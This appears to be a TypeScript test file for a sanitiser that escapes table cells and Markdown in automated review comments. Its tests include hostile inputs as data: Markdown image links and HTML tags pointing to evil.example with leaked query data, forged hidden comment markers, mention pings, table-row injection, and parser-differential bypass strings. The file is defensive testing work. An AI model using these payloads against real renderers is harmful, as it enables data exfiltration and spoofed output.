import { describe, expect, test } from "bun:test";
import { neutralise as engineNeutralise } from "../engine";
import { defuseDetails, escapeCell, neutralise, sanitiseMarkdown } from "./escape";

describe("neutralise", () => {
  test("is the engine's own function, so the two can never drift apart", () => {
    expect(engineNeutralise).toBe(neutralise);
  });

  test("defuses the opening and the closing of an HTML comment", () => {
    expect(neutralise("a <!-- wachi:review --> b")).toBe("a &lt;!-- wachi:review --&gt; b");
  });
});

describe("defuseDetails", () => {
  test("neutralises an opening and a closing details tag, in any case", () => {
    expect(defuseDetails("a </details> b <DETAILS open> c")).toBe("a &lt;/details> b &lt;details open> c");
  });
});

describe("escapeCell", () => {
  test("a long run of spaces with no line break is linear", () => {
    // A quadratic pattern takes minutes on 200,000 spaces; a linear one takes milliseconds.
    // The bound is that loose so a loaded CI runner cannot fail it.
    const start = performance.now();
    expect(escapeCell(`a${" ".repeat(200_000)}b`)).toBe(`a${" ".repeat(200_000)}b`);
    expect(performance.now() - start).toBeLessThan(2_000);
  });

  test("escapes a pipe so it cannot end the cell", () => {
    expect(escapeCell("a | b")).toBe("a \\| b");
  });

  test("turns a newline (LF, CRLF, CR, and the Unicode separators) into one space", () => {
    expect(escapeCell("first\nsecond")).toBe("first second");
    expect(escapeCell("first\r\nsecond")).toBe("first second");
    expect(escapeCell("first\rsecond")).toBe("first second");
    expect(escapeCell("first\u2028second")).toBe("first second");
    expect(escapeCell("first\u2029second")).toBe("first second");
    expect(escapeCell("first\u0085second")).toBe("first second");
    expect(escapeCell("first\n\n\n  second")).toBe("first second");
  });

  test("defuses a details tag so a cell cannot close the collapsed block around it", () => {
    expect(escapeCell("x </details> y")).not.toContain("</details");
  });

  test("escapes a backtick so it cannot open a code span that swallows the next cell", () => {
    expect(escapeCell("use `x` here")).toBe("use \\`x\\` here");
    expect(escapeCell("lone ` tick")).toBe("lone \\` tick");
  });

  test("defuses an HTML comment, also one split by a newline after the first call's collapse", () => {
    const text = escapeCell("<!-- wachiman sha=abc --> and <!\n-- not a comment -->");
    expect(text).not.toContain("<!--");
    expect(text).not.toContain("-->");
    expect(text).toContain("&lt;!-- wachiman sha=abc --&gt;");
  });

  test("trims leading and trailing whitespace", () => {
    expect(escapeCell("  \t padded \n ")).toBe("padded");
  });

  test("a backslash cannot cancel the escape placed after it", () => {
    // `a\|b` must stay one cell: the backslash is doubled, then the pipe escaped.
    expect(escapeCell("a\\|b")).toBe("a\\\\\\|b");
    expect(escapeCell("a\\`b")).toBe("a\\\\\\`b");
  });

  test("a hostile title keeps a table row to its cells", () => {
    const row = `| 🟠 Fix | ${escapeCell("x |\n| injected | row `code` <!-- wachi:review -->")} |`;
    expect(row.split("\n")).toHaveLength(1);
    // Every pipe that is not a delimiter is preceded by a backslash.
    expect(row.replace(/\\\|/g, "").match(/\|/g)).toHaveLength(3);
  });

  test("leaves ordinary text alone and an empty string empty", () => {
    expect(escapeCell("plain title: it works")).toBe("plain title: it works");
    expect(escapeCell("")).toBe("");
    expect(escapeCell("   ")).toBe("");
  });

  test("defuses images, media HTML tags, and @mentions even when wrapped in backticks (since backticks are escaped)", () => {
    const out = escapeCell("see `![exfil](https://evil.example/?d=1)` and `<img src=x>` and `@admin`");
    expect(out).not.toContain("![");
    expect(out).not.toContain("<img");
    expect(out).toContain("@\u200badmin");
  });
});

describe("sanitiseMarkdown", () => {
  const ZWSP = "\u200b";

  test("defuses Markdown images in all forms, including empty alt, reference images, nested links, and double-backslash prefix", () => {
    const cases = [
      "![alt](https://evil.example/leak?d=1)",
      "![](https://evil.example/pixel.png)",
      "![alt][ref]\n\n[ref]: https://evil.example/pixel.png",
      "[![badge](https://evil.example/b.png)](https://example.com)",
      "\\\\![alt](https://evil.example/escaped.png)",
    ];
    for (const input of cases) {
      const out = sanitiseMarkdown(input);
      expect(out).not.toContain("![");
      expect(out).toContain(`!${ZWSP}[`);
    }
  });

  test("defuses HTML media, image, input, and embed tags while leaving ordinary angle-bracket names alone", () => {
    const input =
      '<img src="https://evil.example/x"> <IMG/src=x> <image src="https://evil.example/i"> <input type=image src="https://evil.example/in"> <picture><source srcset="https://evil.example/s"></picture> <svg onload=1> <iframe src=x> <video src=x> <audio src=x> <embed src=x> <object data=x>';
    const out = sanitiseMarkdown(input);
    for (const tag of [
      "<img",
      "<IMG",
      "<image",
      "<input",
      "<picture",
      "<source",
      "<svg",
      "<iframe",
      "<video",
      "<audio",
      "<embed",
      "<object",
    ]) {
      expect(out).not.toContain(tag);
    }
    expect(sanitiseMarkdown("Use <image-name> and <source-file>")).toBe("Use <image-name> and <source-file>");
  });

  test("preserves normal Markdown links and dotted-host URLs containing @, while defusing fake URLs", () => {
    const input =
      "See [MDN docs](https://developer.mozilla.org/en-US/docs/Web) and [@clack/prompts](https://www.npmjs.com/package/@clack/prompts) and https://medium.com/@author/post";
    expect(sanitiseMarkdown(input)).toBe(
      `See [MDN docs](https://developer.mozilla.org/en-US/docs/Web) and [@${ZWSP}clack/prompts](https://www.npmjs.com/package/@clack/prompts) and https://medium.com/@author/post`,
    );

    for (const fake of [
      "https://(@admin",
      "https://x/@admin",
      "https://x.@admin",
      "`https://a.b/x`@admin",
      "**https://a.b/x**@admin",
      "_https://a.b/x_@admin",
      "~~https://a.b/x~~@admin",
      "_italic_@admin",
    ]) {
      expect(sanitiseMarkdown(fake)).toContain(`@${ZWSP}admin`);
    }
  });

  test("defuses @mentions and HTML entity mentions (numeric and &commat;) without breaking emails, sibling refs, or workflow refs", () => {
    const input =
      "Ping @alice, (@bob), @niway-dev/security, &#64;charlie, &#x40;dave, &commat;erin, &COMMAT;frank; keep user@example.com, member@sha:a.ts:1, review.yml@v1.";
    const out = sanitiseMarkdown(input);
    expect(out).toBe(
      `Ping @${ZWSP}alice, (@${ZWSP}bob), @${ZWSP}niway-dev/security, &#64;${ZWSP}charlie, &#x40;${ZWSP}dave, &commat;${ZWSP}erin, &COMMAT;${ZWSP}frank; keep user@example.com, member@sha:a.ts:1, review.yml@v1.`,
    );
  });

  test("defuses parser-differential bypasses unconditionally (escaped backticks, CRLF, whitespace lines, block interrupts, tables, list/HTML fences, prefix fences)", () => {
    const bypasses = [
      "\\`![x](https://evil.example/1)`",
      "`x\n \n![x](https://evil.example/2) `",
      "`x\r\n\r\n![x](https://evil.example/3) `",
      "`x\n# h ![x](https://evil.example/4) `",
      "| `c | ![x](https://evil.example/5) ` |",
      "- note\n  ```\n![x](https://evil.example/6)\n```",
      "<div>\n```\n<img src=https://evil.example/7>\n```",
      "```\n![x](https://evil.example/8)\n```",
      "lone ` tick ![exfil](https://evil.example/9) <img src=x> @admin",
    ];
    for (const input of bypasses) {
      const out = sanitiseMarkdown(input);
      expect(out).not.toContain("![");
      expect(out).not.toContain("<img");
      expect(out).not.toContain("@admin");
    }
  });

  test("defuses HTML comments, images, media tags, and mentions inside code blocks with invisible ZWSP so visual layout stays readable", () => {
    const input = [
      "```ts",
      "@Injectable()",
      "const md = '![alt](https://evil.example/x) <img src=x>';",
      "// <!-- wachi:review -->",
      "```",
    ].join("\n");
    const out = sanitiseMarkdown(input);
    expect(out).toContain(`@${ZWSP}Injectable()`);
    expect(out).not.toContain("![");
    expect(out).not.toContain("<img");
    expect(out).toContain(`<${ZWSP}img src=x>`);
    expect(out).not.toContain("<!-- wachi:review -->");
    expect(out).toContain("&lt;!-- wachi:review --&gt;");
  });

  test("handles pathological inputs in linear time", () => {
    const start = performance.now();
    const input = "` ".repeat(50_000) + "![x](https://evil.example/x) @admin";
    const out = sanitiseMarkdown(input);
    expect(performance.now() - start).toBeLessThan(2_000);
    expect(out).not.toContain("![");
    expect(out).toContain(`@${ZWSP}admin`);
  });
});
